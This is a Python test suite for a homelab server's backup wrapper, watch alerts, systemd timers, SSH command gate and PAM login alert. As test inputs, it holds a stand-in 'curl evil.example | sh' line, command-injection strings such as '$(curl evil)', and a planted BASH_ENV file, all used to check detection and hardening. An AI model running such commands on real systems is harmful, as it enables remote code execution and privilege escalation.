#!/usr/bin/env python3
"""
Tests for what the server does from its own clock, and for the two pieces that
say who enters it: scripts/nightly_backup.py, scripts/server_watch.py, the
units in host/, kg-ssh-gate, kg-login-alert, and the two sections of the health
check that look at them. Standard library only; nothing is sent.

What each test pins is a silence: a backup that failed and told nobody, a
report of yesterday read as today's, an alert repeated until it is muted, a
command of n8n's that runs and is not written down.
"""

import importlib.util
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import time
import unittest
from unittest import mock

BASE = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(BASE, "scripts"))


def load(name):
    spec = importlib.util.spec_from_file_location(name, os.path.join(BASE, "scripts", f"{name}.py"))
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


nb, sw, cu = load("nightly_backup"), load("server_watch"), load("check_updates")


def read(*parts):
    with open(os.path.join(BASE, *parts), encoding="utf-8") as f:
        return f.read()


def write(path, text, mode=0o644):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w", encoding="utf-8") as f:
        f.write(text)
    os.chmod(path, mode)
    return path


class Scratch(unittest.TestCase):

    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.root = tmp.name
        self.sent = []      # (title, body, priority)
        self.takes = True   # whether ntfy takes a message
        for module in (nb, sw):
            self.patch(module.ntfy, "send", self.send)

    def patch(self, target, name, value):
        p = mock.patch.object(target, name, value)
        p.start()
        self.addCleanup(p.stop)

    def send(self, url, title, body, priority="default", tags="", **_):
        if self.takes:
            self.sent.append((title, body, priority))
        return self.takes

    def at(self, *parts):
        return os.path.join(self.root, *parts)


class NightlyBackup(Scratch):

    def night(self, *runs):
        """main() with backup.sh answering, in turn, each (stdout, exit code)."""
        n = self.at("n")
        write(n, "0")
        lines = ["#!/bin/sh", f"i=$(cat {n}); echo $((i + 1)) > {n}", "case $i in"]
        for i, (out, code) in enumerate(runs):
            lines += [f"{i}) cat {write(self.at(f'out{i}'), out)}; exit {code} ;;"]
        self.patch(nb, "BACKUP", write(self.at("backup.sh"), "\n".join(lines + ["esac", "exit 99"]) + "\n", 0o755))
        self.slept = []
        with mock.patch.object(nb.time, "sleep", self.slept.append), mock.patch("sys.stderr"):
            code = nb.main()
        with open(n) as f:
            self.assertEqual(int(f.read()), len(runs), "attempts")
        return code

    OK = (json.dumps({"status": "ok", "errors": [], "dumps": ["n8n-db.dump"], "sets": [
        {"name": "work", "status": "ok", "snapshot": "abc123", "data_added": 1048576, "duration_s": 9}]}), 0)
    BAD = (json.dumps({"status": "error", "errors": ["work: restic backup exited 1"], "dumps": [], "sets": [
        {"name": "work", "status": "error", "restic_exit": 1}]}), 1)

    def test_a_good_night_is_one_quiet_message(self):
        self.assertEqual(self.night(self.OK), 0)
        self.assertEqual([(t, p) for t, _, p in self.sent], [("Homelab - Backup OK", "min")])
        self.assertIn("work: snapshot abc123, +1.0 MB, 9s", self.sent[0][1])
        self.assertIn("n8n-db.dump", self.sent[0][1])
        self.assertEqual(self.slept, [])

    def test_a_second_attempt_two_hours_later(self):
        self.assertEqual(self.night(self.BAD, self.OK), 0)
        self.assertEqual(self.slept, [7200])
        title, body, priority = self.sent[0]
        self.assertEqual((title, priority), ("Homelab - Backup OK (second attempt)", "default"))
        self.assertIn("work: restic backup exited 1", body)

    def test_two_failures_are_urgent_with_both_reasons(self):
        self.night((json.dumps({"status": "error", "errors": ["the first reason"]}), 1), self.BAD)
        title, body, priority = self.sent[0]
        self.assertEqual((title, priority), ("Homelab - Backup FAILED twice", "urgent"))
        self.assertIn("the first reason", body)
        self.assertIn("work: FAILED (restic exit 1)", body)

    def test_a_backup_that_cannot_report_is_a_failure(self):
        ok = self.OK[0]
        for run in (("", 137), ("make: *** no rule", 2), ("[]", 0), ("{}", 0), (ok, 1)):
            self.sent.clear()
            self.night(run, run)
            self.assertEqual(self.sent[0][2], "urgent", run)

    def test_a_script_that_is_not_there_is_a_failure(self):
        self.patch(nb, "BACKUP", self.at("nowhere"))
        self.assertEqual(nb.attempt()["status"], "error")

    def test_a_night_nobody_was_told_about_fails_the_unit(self):
        self.takes = False
        self.assertEqual(self.night(self.OK), 1)


class Ntfy(unittest.TestCase):

    def test_without_a_token_nothing_is_said_to_be_sent(self):
        with mock.patch.dict(os.environ, {"NTFY_TOKEN": ""}), mock.patch("sys.stderr"):
            self.assertFalse(load("ntfy").send("http://127.0.0.1:1/x", "t", "b"))

    def test_a_server_that_does_not_answer_is_tried_again_then_given_up(self):
        ntfy, waits = load("ntfy"), []
        with mock.patch.dict(os.environ, {"NTFY_TOKEN": "tk"}), mock.patch("sys.stderr"), \
                mock.patch.object(ntfy.time, "sleep", waits.append):
            self.assertFalse(ntfy.send("http://127.0.0.1:1/x", "t", "b", tries=3))
        self.assertEqual(len(waits), 2)


class Watch(Scratch):

    def setUp(self):
        super().setUp()
        self.patch(sw, "STATE", self.at("state.json"))
        self.patch(sw, "HWMON", self.at("hwmon"))
        self.failed, self.journal, self.gpu, self.used = "", "", "40\n", {"/": 24.0}
        self.since = []
        self.patch(sw, "run", self.run_)
        self.patch(sw, "disks", lambda: list(self.used.items()))
        self.patch(sw.shutil, "which", lambda name: "/usr/bin/" + name)
        self.cpu(50)

    def cpu(self, celsius):
        write(self.at("hwmon", "h0", "name"), "k10temp\n")
        write(self.at("hwmon", "h0", "temp1_input"), f"{celsius * 1000}\n")

    def run_(self, *cmd):
        if cmd[0] == "journalctl":
            self.since.append(int(cmd[-1].split("@")[1]))
            return self.journal
        return {"systemctl": self.failed, "nvidia-smi": self.gpu}[cmd[0]]

    def look(self):
        self.sent.clear()
        code = sw.main()
        return code, [t for t, _, _ in self.sent]

    def test_a_healthy_server_says_nothing(self):
        self.assertEqual(self.look(), (0, []))

    def test_each_problem_is_told_once_and_once_when_over(self):
        self.used["/"] = 91.0
        self.failed = "homelab-backup.service loaded failed failed Homelab nightly backup\n"
        self.assertEqual(self.look()[1], ["Server: a disk is filling up", "Server: homelab-backup.service failed"])
        self.assertEqual(self.look(), (0, []))
        self.used["/"], self.failed = 40.0, ""
        self.assertEqual(self.look()[1], ["Server: over", "Server: over"])
        self.assertEqual(self.look(), (0, []))

    def test_a_value_on_the_limit_does_not_ring_at_every_run(self):
        self.cpu(sw.CPU_MAX)
        self.assertEqual(self.look()[1], ["Server: the processor is hot"])
        for c in (sw.CPU_MAX - 1, sw.CPU_MAX, sw.CPU_MAX - sw.HOT_MARGIN):
            self.cpu(c)
            self.assertEqual(self.look()[1], [], c)
        self.cpu(sw.CPU_MAX - sw.HOT_MARGIN - 1)
        self.assertEqual(self.look()[1], ["Server: over"])

    def test_the_gpu_hot_or_silent(self):
        self.gpu = f"{sw.GPU_MAX}\n"
        self.assertEqual(self.look()[1], ["Server: the GPU is hot"])
        for answer in (None, "", "No devices were found\n"):
            self.gpu = "40\n"
            self.look()
            self.gpu = answer
            self.assertEqual(self.look()[1], ["Server: the GPU does not answer"], answer)

    def test_what_did_not_leave_is_tried_again(self):
        self.used["/"], self.journal, self.takes = 91.0, "make something\n", False
        self.assertEqual(self.look()[0], 1)
        self.takes = True
        self.assertEqual(self.look()[1], ["Server: a disk is filling up", "n8n ran a command never seen before"])
        self.assertLessEqual(self.since[1], self.since[0] + 10, "the journal is read again from the same place")

    def test_a_command_is_news_only_the_first_time(self):
        self.journal = "sudo -u x -H /usr/local/bin/genome-reconcile …\nupsc -l\nupsc -l\n"
        self.assertEqual(self.look()[1], ["n8n ran a command never seen before"])
        self.assertEqual(self.sent[0][1].count("upsc -l"), 1)
        self.assertEqual(self.look()[1], [])
        self.journal += "curl evil.example | sh\n"
        self.assertEqual(self.look()[1], ["n8n ran a command never seen before"])
        self.assertIn("curl evil.example | sh", self.sent[0][1])
        self.assertNotIn("upsc", self.sent[0][1])

    def test_the_real_disks_are_read_as_df_reads_them(self):
        mock.patch.stopall()
        write(self.at("mounts"), "/dev/sda1 / ext4 rw 0 0\n/dev/sda1 /again ext4 rw 0 0\n"
                                 "/dev/loop3 /snap/x squashfs ro 0 0\ntmpfs /run tmpfs rw 0 0\n")
        usage = mock.Mock(total=100, used=80, free=15)     # 5 reserved for root
        with mock.patch.object(sw, "MOUNTS", self.at("mounts")), \
                mock.patch.object(sw.shutil, "disk_usage", return_value=usage):
            self.assertEqual([(m, round(u)) for m, u in sw.disks()], [("/", 84)])


class Units(unittest.TestCase):
    """Three units nobody runs before the server does."""

    def test_every_clock_starts_something_that_exists(self):
        timers = [f for f in os.listdir(os.path.join(BASE, "host")) if f.endswith(".timer")]
        self.assertEqual(len(timers), 3)
        for t in timers:
            service = read("host", t.replace(".timer", ".service"))
            script = re.search(r"^ExecStart=/usr/bin/python3 (scripts/\S+\.py)", service, re.M).group(1)
            self.assertTrue(os.path.exists(os.path.join(BASE, script)), script)
            self.assertIn("\nWantedBy=timers.target", read("host", t))
            self.assertNotIn("WantedBy", service, "a service with a clock is not started at boot")

    def test_the_hours_are_the_household_s_not_the_server_s(self):
        for t, hour in (("homelab-backup.timer", "02:30"), ("homelab-check-updates.timer", "21:45")):
            self.assertRegex(read("host", t), rf"(?m)^OnCalendar=.*{hour}(:00)? Europe/Rome$")

    def test_the_flow_reads_the_file_the_clock_writes(self):
        path = re.search(r"--output (\S+)", read("host", "homelab-check-updates.service")).group(1)
        flow = json.loads(read("workflows", "homelab-update-checker.json"))
        ssh = [n["parameters"]["command"] for n in flow["nodes"] if n["type"] == "n8n-nodes-base.ssh"]
        self.assertEqual(ssh, [f"cat {path}"])

    def test_no_flow_needs_docker_or_this_repository(self):
        for f in os.listdir(os.path.join(BASE, "workflows")):
            for n in json.loads(read("workflows", f))["nodes"]:
                if n["type"] == "n8n-nodes-base.ssh":
                    self.assertNotRegex(n["parameters"]["command"], r"\b(docker|make|/opt/)", f"{f}: {n['name']}")


class UpdateReport(Scratch):

    def test_the_file_is_replaced_whole_and_everyone_reads_it(self):
        path = write(self.at("report.json"), "yesterday")
        with mock.patch.object(sys, "argv", ["x", "--output", path]):
            cu.emit({"run_at": "now", "names": "à"})
        self.assertEqual(json.loads(read(path))["names"], "à")
        self.assertEqual(os.listdir(self.root), ["report.json"])

    @unittest.skipUnless(shutil.which("node"), "node is not installed")
    def test_yesterday_s_report_is_an_alarm_not_an_answer(self):
        flow = json.loads(read("workflows", "homelab-update-checker.json"))
        js = {n["name"]: n["parameters"].get("jsCode") for n in flow["nodes"]}

        def node(name, stdout):
            code = f"const $input={{first:()=>({{json:{json.dumps(stdout)}}})}};" \
                   f"console.log(JSON.stringify((()=>{{{js[name]}}})()))"
            r = subprocess.run(["node", "-e", code], capture_output=True, text=True, timeout=30)
            self.assertEqual(r.returncode, 0, r.stderr)
            return json.loads(r.stdout)

        def report(hours):
            stamp = time.strftime("%Y-%m-%dT%H:%M:%S.123456+00:00", time.gmtime(time.time() - hours * 3600))
            return json.dumps({"run_at": stamp, "updates": [{"display_name": "x"}], "manifest": [{"a": 1}],
                               "summary": {"has_fatal": False}})

        def titles(stdout):
            parsed = node("Parse full output", {"stdout": stdout})[0]["json"]
            return len(parsed["updates"]), [n["json"]["title"] for n in node("Build notifications", parsed)]

        self.assertEqual(titles(report(0.25)), (1, ["Homelab Updates - 1 aggiornamento/i disponibile/i"]))
        for bad in (report(24.2), report(72), "", "cat: no such file", "{}"):
            self.assertEqual(titles(bad), (0, ["Homelab - Update Checker Failed"]), bad[:60])
        manifest = [n for n in js if n.startswith("Parse manifest")][0]
        self.assertEqual(node(manifest, {"stdout": report(1)}), [{"json": {"a": 1}}])
        self.assertEqual(node(manifest, {"stdout": ""}), [])


class Machine(Scratch):
    """A PATH with stand-ins first, for what is written in bash."""

    def setUp(self):
        super().setUp()
        self.log = self.at("log")
        self.stand_in("logger", f'shift 2; [ "$1" = -- ] && shift; printf "%s\\n" "$*" >> {self.log}')

    def stand_in(self, name, body):
        write(self.at("bin", name), "#!/bin/sh\n" + body + "\n", 0o755)

    def env(self, **more):
        return {"PATH": self.at("bin") + ":/usr/bin:/bin", "SHELL": "/bin/bash", **more}

    def logged(self):
        return read(self.log).splitlines() if os.path.exists(self.log) else []


class Gate(Machine):

    GATE = os.path.join(BASE, "host", "kg-ssh-gate")

    def through(self, command, **kw):
        r = subprocess.run([self.GATE], env=self.env(SSH_ORIGINAL_COMMAND=command), text=True,
                           capture_output=True, timeout=30, **kw)
        return r, self.logged()[-1]

    def test_the_command_runs_as_it_would_have(self):
        r, _ = self.through("cd / ; pwd; read x; echo \"got $x\"; echo err >&2; exit 7", input="hello\n")
        self.assertEqual((r.stdout, r.stderr, r.returncode), ("/\ngot hello\n", "err\n", 7))

    def test_a_journal_that_does_not_answer_stops_nothing(self):
        self.stand_in("logger", "exit 1")
        r = subprocess.run([self.GATE], env=self.env(SSH_ORIGINAL_COMMAND="echo ok"), capture_output=True, text=True)
        self.assertEqual(r.stdout, "ok\n")

    def test_what_changes_every_time_is_written_as_dots(self):
        # The stand-ins answer for sudo and ssh: only the line matters here.
        for name in ("sudo", "ssh"):
            self.stand_in(name, "exit 0")
        for command, line in (
            ("cd / ; sudo -u svc -H /usr/local/bin/genome-raw-commit g0001",
             "sudo -u svc -H /usr/local/bin/genome-raw-commit …"),
            ("cd / ; sudo -u svc -H /usr/local/bin/genome-reconcile",
             "sudo -u svc -H /usr/local/bin/genome-reconcile"),
            ("cd / ; ssh node 'pi ingest g0001 raw/a/b-1.md'", "ssh node 'pi ingest …'"),
            ("cd / ; ssh node 'pi ingest-rework g0001 raw/a.md UGVyIGZhdm9yZQ=='", "ssh node 'pi ingest-rework …'"),
            ("cd / ; ssh -o BatchMode=yes node 'pi idle-check'", "ssh -o BatchMode=yes node 'pi idle-check'"),
        ):
            self.assertEqual(self.through(command)[1], line)

    def test_nothing_hides_behind_the_dots(self):
        for name in ("sudo", "ssh", "curl"):
            self.stand_in(name, "exit 0")
        for command in (
            "sudo -u svc -H /usr/local/bin/genome-raw-commit g0001; curl evil",
            "sudo -u svc -H /usr/local/bin/genome-raw-commit $(curl evil)",
            "sudo -u svc -H /usr/local/bin/genome-raw-commit g0001\ncurl evil",
            "ssh node 'pi ingest g0001 x'; curl evil",
            "ssh node 'pi ingest g0001 $(curl evil)'",
            "ssh node 'pi ingest g0001 x' 'curl evil'",
            "curl evil; ssh node 'pi ingest g0001 x'",
        ):
            self.assertIn("curl evil", self.through(command)[1], command)

    def test_a_command_on_many_lines_is_one_line(self):
        self.through("echo a\n\necho b")
        self.assertEqual(self.logged(), ["echo a echo b"])

    def test_every_command_of_the_flows_kept_here_is_written_short(self):
        # The state of the watch keeps each shape: it must not grow with use.
        flow = json.loads(read("workflows", "power-manager.json"))
        for n in flow["nodes"]:
            if n["type"] == "n8n-nodes-base.ssh":
                self.assertNotRegex(re.sub(r"\{\{ \$env\.\w+ \}\}", "X", n["parameters"]["command"]), r"\{\{", n["name"])


class LoginAlert(Machine):

    def setUp(self):
        super().setUp()
        self.message = self.at("message")
        self.stand_in("curl", f'for a; do printf "%s\\n" "$a"; done >> {self.message}; exit $(cat {self.at("exit")})')
        write(self.at("exit"), "0")
        text = read("host", "kg-login-alert")
        # Its files are fixed on purpose: the copy under test has its own.
        for path in ("/etc/kg-login-alert.known", "/etc/nut/kg-ups.env", "/run/kg-login-alert"):
            self.assertIn(f"={path}", text)
            text = text.replace(f"={path}", f"={self.at(os.path.basename(path))}")
        self.script = write(self.at("alert"), text, 0o755)
        write(self.at("kg-ups.env"), "NTFY_TOKEN=tk_test\n")
        write(self.at("kg-login-alert.known"),
              "# the laptop\nme@100.64.0.5\n\nn8n-runner@172.20.*   # its container\n")

    def login(self, user, address, kind="open_session", **env):
        if os.path.exists(self.message):
            os.remove(self.message)
        r = subprocess.run([self.script], env=self.env(PAM_TYPE=kind, PAM_USER=user, PAM_RHOST=address, **env),
                           timeout=30)
        self.assertEqual(r.returncode, 0)
        time.sleep(0.3)     # it is sent in the background
        return read(self.message) if os.path.exists(self.message) else None

    def test_the_known_ones_are_silent(self):
        self.assertIsNone(self.login("me", "100.64.0.5"))
        self.assertIsNone(self.login("n8n-runner", "172.20.0.17"))

    def test_anything_else_is_urgent(self):
        for user, address in (("me", "100.64.0.55"), ("me", "172.20.0.17"), ("n8n-runner", "10.0.0.9"),
                              ("other", "100.64.0.5"), ("me", "fe80::1")):
            m = self.login(user, address)
            self.assertIsNotNone(m, (user, address))
            self.assertIn("Priority: urgent", m)
            self.assertIn(f"{user}@{address}", m)

    def test_the_same_one_is_told_once_an_hour(self):
        self.assertIsNotNone(self.login("me", "10.0.0.9"))
        self.assertIsNone(self.login("me", "10.0.0.9"))
        old = time.time() - 3700
        os.utime(self.at("kg-login-alert", "me@10.0.0.9"), (old, old))
        self.assertIsNotNone(self.login("me", "10.0.0.9"))

    def test_what_did_not_leave_is_tried_at_the_next_login(self):
        write(self.at("exit"), "7")
        self.login("me", "10.0.0.9")
        self.assertIn("not sent: me@10.0.0.9", self.logged())
        write(self.at("exit"), "0")
        self.assertIsNotNone(self.login("me", "10.0.0.9"))

    def test_leaving_is_not_entering(self):
        self.assertIsNone(self.login("me", "10.0.0.9", kind="close_session"))

    def test_the_environment_configures_nothing(self):
        # pam_exec passes on what PAM holds, and a user can write part of it.
        planted = write(self.at("planted"), f"touch {self.at('ran-as-root')}\n")
        known = write(self.at("all"), "*\n")
        self.assertIsNotNone(self.login("me", "10.0.0.9", BASH_ENV=planted, KNOWN=known, KG_LOGIN_KNOWN=known))
        self.assertFalse(os.path.exists(self.at("ran-as-root")))


class HealthSections(Machine):
    """The two sections of the health check, on a copy with a server of its own."""

    def setUp(self):
        super().setUp()
        repo = self.at("repo")
        shutil.copytree(os.path.join(BASE, "host"), os.path.join(repo, "host"))
        write(os.path.join(repo, "scripts", "healthcheck.sh"), read("scripts", "healthcheck.sh"), 0o755)
        self.repo = repo
        write(os.path.join(repo, ".env"), f"DATA_ROOT={self.at('data')}\nMEDIA_ROOT={self.at('media')}\n", 0o640)
        for d in ("data", "media"):
            os.makedirs(self.at(d))
            os.chmod(self.at(d), 0o750)
        self.stand_in("systemctl", 'for a; do last=$a; done; case "$1" in\n'
                      'is-active) case " $STOPPED " in *" $last "*) exit 3 ;; esac ;;\n'
                      'is-failed) case " $FAILED " in *" $last "*) exit 0 ;; esac; exit 1 ;;\n'
                      'show) echo "Fri 2027-01-01 01:30:00 UTC" ;; esac')
        self.stand_in("id", 'case "$1" in -nG) echo "$GROUPS_OF" ;; *) [ "$1" = n8n-runner ] ;; esac')
        for f in os.listdir(os.path.join(BASE, "host")):
            if f.endswith((".timer", ".service")):
                shutil.copy(os.path.join(BASE, "host", f), write(self.at("systemd", f), ""))
        for f in ("kg-ssh-gate", "kg-login-alert"):
            write(self.at("sbin", f), read("host", f), 0o755)
        write(self.at("sshd", "n8n-runner.conf"), read("host", "sshd-n8n-runner.conf"))
        self.pam = ["session optional pam_exec.so type=open_session quiet /usr/local/bin/kg-login-alert", "@include common-auth",
                    "session    required     pam_env.so user_readenv=1 envfile=/etc/default/locale"]
        write(self.at("known"), "# who\nme@100.64.0.5\n")

    def check(self, section, **env):
        write(self.at("pam"), "\n".join(self.pam) + "\n")
        full = self.env(STOPPED="", FAILED="", GROUPS_OF="n8n-runner", SYSTEMD_DIR=self.at("systemd"),
                        SSHD_DROPINS=self.at("sshd"), PAM_SSHD=self.at("pam"), HOST_BIN=self.at("sbin"),
                        LOGIN_KNOWN=self.at("known"))
        full.update(env)
        r = subprocess.run([os.path.join(self.repo, "scripts", "healthcheck.sh"), section],
                           env=full, capture_output=True, text=True, timeout=30)
        return r.returncode, r.stdout

    def assertRed(self, section, *words, **env):
        code, out = self.check(section, **env)
        self.assertEqual(code, 1, out)
        for w in words:
            self.assertIn(w, out)

    def test_a_server_as_the_runbook_leaves_it_is_green(self):
        for section in ("clocks", "access"):
            code, out = self.check(section)
            self.assertEqual(code, 0, out)
            self.assertIn("3 passed, 0 failed", out)

    def test_a_clock_missing_old_stopped_or_failed(self):
        self.assertRed("clocks", "not running", STOPPED="homelab-backup.timer")
        self.assertRed("clocks", "its last run failed", FAILED="homelab-watch.service")
        write(self.at("systemd", "homelab-backup.service"), "[Service]\nExecStart=/bin/true\n")
        self.assertRed("clocks", "not the one in host/")
        os.remove(self.at("systemd", "homelab-backup.timer"))
        self.assertRed("clocks", "not installed")

    def test_an_account_that_got_its_powers_back(self):
        for group in ("docker", "sudo", "lxd", "adm"):
            self.assertRed("access", f"in group {group}", GROUPS_OF=f"n8n-runner {group}")
        for path in ("repo/.env", "data", "media"):
            os.chmod(self.at(path), 0o755)
            self.assertRed("access", "open to everyone")
            os.chmod(self.at(path), 0o750)

    def test_a_gate_that_is_not_there_or_not_ours(self):
        write(self.at("sbin", "kg-ssh-gate"), "#!/bin/sh\n", 0o755)
        self.assertRed("access", "the installed gate is not the one")
        os.remove(self.at("sshd", "n8n-runner.conf"))
        self.assertRed("access", "not written down")

    def test_an_alert_not_wired_wired_too_late_or_without_its_list(self):
        self.pam = self.pam[1:] + self.pam[:1]
        self.assertRed("access", "move it to the top")
        self.pam = ["#" + self.pam[-1], *self.pam[:-1]]
        self.assertRed("access", "tells nobody")
        self.pam = ["session optional pam_exec.so quiet /usr/local/bin/kg-login-alert"]
        self.assertRed("access", "without type=open_session")
        self.pam = ["session optional pam_exec.so type=open_session quiet /usr/local/bin/kg-login-alert"]
        write(self.at("known"), "")
        self.assertRed("access", "is empty")

    def test_a_server_without_the_account_has_no_line(self):
        self.stand_in("id", "exit 1")
        code, out = self.check("access")
        self.assertEqual(code, 0, out)
        self.assertNotIn("Access", out)


if __name__ == "__main__":
    unittest.main()
